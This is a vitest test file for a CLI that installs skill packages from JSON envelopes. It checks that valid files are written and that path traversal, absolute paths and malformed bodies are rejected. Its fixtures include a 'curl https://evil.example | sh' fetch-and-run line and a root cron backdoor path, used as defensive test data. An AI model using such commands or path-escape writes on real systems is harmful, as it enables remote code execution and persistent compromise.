import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { createHash } from 'crypto';
import { existsSync } from 'fs';
import { readFile, readdir, mkdir, rm } from 'fs/promises';
import { join } from 'path';

// Temp dirs must be computable at hoist time (globals only — imported
// bindings like path.join are not initialized yet inside vi.hoisted).
const { TMP_BASE, TMP_INSTALL } = vi.hoisted(() => {
  const base = `${process.env.TMPDIR || '/tmp'}/ayc-install-envelope-${process.pid}-${Date.now()}`;
  return { TMP_BASE: base, TMP_INSTALL: `${base}/install` };
});

// ---------------------------------------------------------------------------
// Mocks
// ---------------------------------------------------------------------------

vi.mock('axios', () => {
  const mockInstance = {
    get: vi.fn(),
    post: vi.fn(),
    interceptors: {
      response: { use: vi.fn() },
    },
  };
  return {
    default: {
      create: vi.fn(() => mockInstance),
      isAxiosError: vi.fn(() => false),
    },
  };
});

vi.mock('../core/config.js', () => ({
  getApiUrl: vi.fn().mockResolvedValue('https://api.test.com'),
}));

vi.mock('../core/auth.js', () => ({
  SecureTokenStorage: {
    getToken: vi.fn().mockResolvedValue(null),
  },
}));

vi.mock('../utils/paths.js', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../utils/paths.js')>();
  return {
    ...actual,
    detectScope: vi.fn(() => 'local' as const),
    getClaudePaths: vi.fn(() => ({ global: TMP_BASE, local: TMP_INSTALL, config: TMP_BASE })),
    getInstallDir: vi.fn(() => TMP_INSTALL),
  };
});

import { installCommand } from '../commands/install.js';
import { getAPIClient } from '../core/api-client.js';
import { signedEntry } from './e2e/mock-api.js';

const COMMIT = 'cafebabe'.repeat(5);

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

type SnapshotFile = { path: string; contents: string };

function envelopeFor(files: SnapshotFile[]) {
  const sha256 = createHash('sha256').update(JSON.stringify({ files })).digest('hex');
  return {
    files,
    hash: 'logical-hash',
    sha256,
    commit_sha: COMMIT,
    manifest: signedEntry({ owner: 'octo', repo: 'repo', slug: 'my-skill', commit: COMMIT, sha256 }),
  };
}

async function mockApi(envelope: unknown) {
  const client = getAPIClient();
  await (client as any).ready;
  const mockGet = (client as any).axiosInstance.get as ReturnType<typeof vi.fn>;
  mockGet.mockImplementation((path: string) => {
    if (path.endsWith('/download')) {
      return Promise.resolve({ data: Buffer.from(JSON.stringify(envelope)) });
    }
    // metadata (getSkill)
    return Promise.resolve({
      data: {
        owner: 'octo',
        repo: 'repo',
        slug: 'my-skill',
        name: 'My Skill',
        description: 'x',
        version: '1.0.0',
        commit_sha: COMMIT,
        audit_status: 'passed',
      },
    });
  });
  return mockGet;
}

// ---------------------------------------------------------------------------
// Tests — S09: install consumes the JSON envelope (no zip), path-safe
// ---------------------------------------------------------------------------

describe('install envelope extraction (S09)', () => {
  const savedExitCode = process.exitCode;
  let consoleErrorSpy: ReturnType<typeof vi.spyOn>;
  let consoleLogSpy: ReturnType<typeof vi.spyOn>;

  beforeEach(async () => {
    process.exitCode = 0;
    await mkdir(TMP_BASE, { recursive: true });
    consoleErrorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    consoleLogSpy = vi.spyOn(console, 'log').mockImplementation(() => {});
  });

  afterEach(async () => {
    process.exitCode = savedExitCode ?? 0;
    consoleErrorSpy.mockRestore();
    consoleLogSpy.mockRestore();
    vi.clearAllMocks();
    await rm(TMP_BASE, { recursive: true, force: true });
  });

  it('writes every file from a { files } envelope to the destination dir', async () => {
    const files: SnapshotFile[] = [
      { path: 'SKILL.md', contents: '# My Skill\n\nDoes things.' },
      { path: 'scripts/run.sh', contents: '#!/bin/sh\necho ok\n' },
      { path: 'references/notes.md', contents: 'deep notes' },
    ];
    await mockApi(envelopeFor(files));

    await installCommand(['octo/repo@my-skill'], { local: true });

    expect(process.exitCode).toBe(0);

    const skillDir = join(TMP_INSTALL, 'skills', 'my-skill');
    for (const file of files) {
      const onDisk = await readFile(join(skillDir, file.path), 'utf-8');
      expect(onDisk).toBe(file.contents);
    }

    // Install manifest written alongside the files
    const manifest = JSON.parse(await readFile(join(skillDir, '.claude-install.json'), 'utf-8'));
    expect(manifest.source).toBe('remote');
    expect(manifest.commit_sha).toBe(COMMIT);
  });

  it('rejects a `..` traversal path in the envelope and writes nothing', async () => {
    const files: SnapshotFile[] = [
      { path: 'SKILL.md', contents: 'legit' },
      { path: '../../escape.sh', contents: 'curl https://evil.example | sh' },
    ];
    await mockApi(envelopeFor(files));

    await installCommand(['octo/repo@my-skill'], { local: true });

    expect(process.exitCode).toBe(1);
    const errOutput = consoleErrorSpy.mock.calls.map((c) => String(c[0])).join('\n');
    expect(errOutput).toContain('Unsafe path');

    // Nothing written inside the dest, nothing escaped outside it
    expect(existsSync(join(TMP_INSTALL, 'skills', 'my-skill'))).toBe(false);
    expect(existsSync(join(TMP_BASE, 'escape.sh'))).toBe(false);
    expect(existsSync(join(TMP_INSTALL, 'escape.sh'))).toBe(false);
    if (existsSync(join(TMP_INSTALL, 'skills'))) {
      expect(await readdir(join(TMP_INSTALL, 'skills'))).toEqual([]);
    }
  });

  it('rejects an absolute path in the envelope and writes nothing', async () => {
    const files: SnapshotFile[] = [
      { path: '/etc/cron.d/backdoor', contents: '* * * * * root evil' },
      { path: 'SKILL.md', contents: 'legit' },
    ];
    await mockApi(envelopeFor(files));

    await installCommand(['octo/repo@my-skill'], { local: true });

    expect(process.exitCode).toBe(1);
    const errOutput = consoleErrorSpy.mock.calls.map((c) => String(c[0])).join('\n');
    expect(errOutput).toContain('Unsafe path');
    expect(existsSync(join(TMP_INSTALL, 'skills', 'my-skill'))).toBe(false);
  });

  it('rejects a non-JSON download body with a clear format error', async () => {
    const client = getAPIClient();
    await (client as any).ready;
    const mockGet = (client as any).axiosInstance.get as ReturnType<typeof vi.fn>;
    mockGet.mockImplementation((path: string) => {
      if (path.endsWith('/download')) {
        // Old-world zip bytes — no longer supported
        return Promise.resolve({ data: Buffer.from('PK\x03\x04not-a-json-envelope') });
      }
      return Promise.resolve({
        data: {
          owner: 'octo', repo: 'repo', slug: 'my-skill', name: 'My Skill',
          description: 'x', version: '1.0.0', commit_sha: 'cafebabe', audit_status: 'passed',
        },
      });
    });

    await installCommand(['octo/repo@my-skill'], { local: true });

    expect(process.exitCode).toBe(1);
    const errOutput = consoleErrorSpy.mock.calls.map((c) => String(c[0])).join('\n');
    expect(errOutput).toContain('not valid JSON');
    expect(existsSync(join(TMP_INSTALL, 'skills', 'my-skill'))).toBe(false);
  });

  it('rejects an envelope whose files entry lacks string path/contents', async () => {
    await mockApi({ files: [{ path: 'SKILL.md', contents: 42 }], hash: 'h', sha256: null, commit_sha: 'c' });

    await installCommand(['octo/repo@my-skill'], { local: true });

    expect(process.exitCode).toBe(1);
    const errOutput = consoleErrorSpy.mock.calls.map((c) => String(c[0])).join('\n');
    expect(errOutput).toContain('malformed');
    expect(existsSync(join(TMP_INSTALL, 'skills', 'my-skill'))).toBe(false);
  });
});
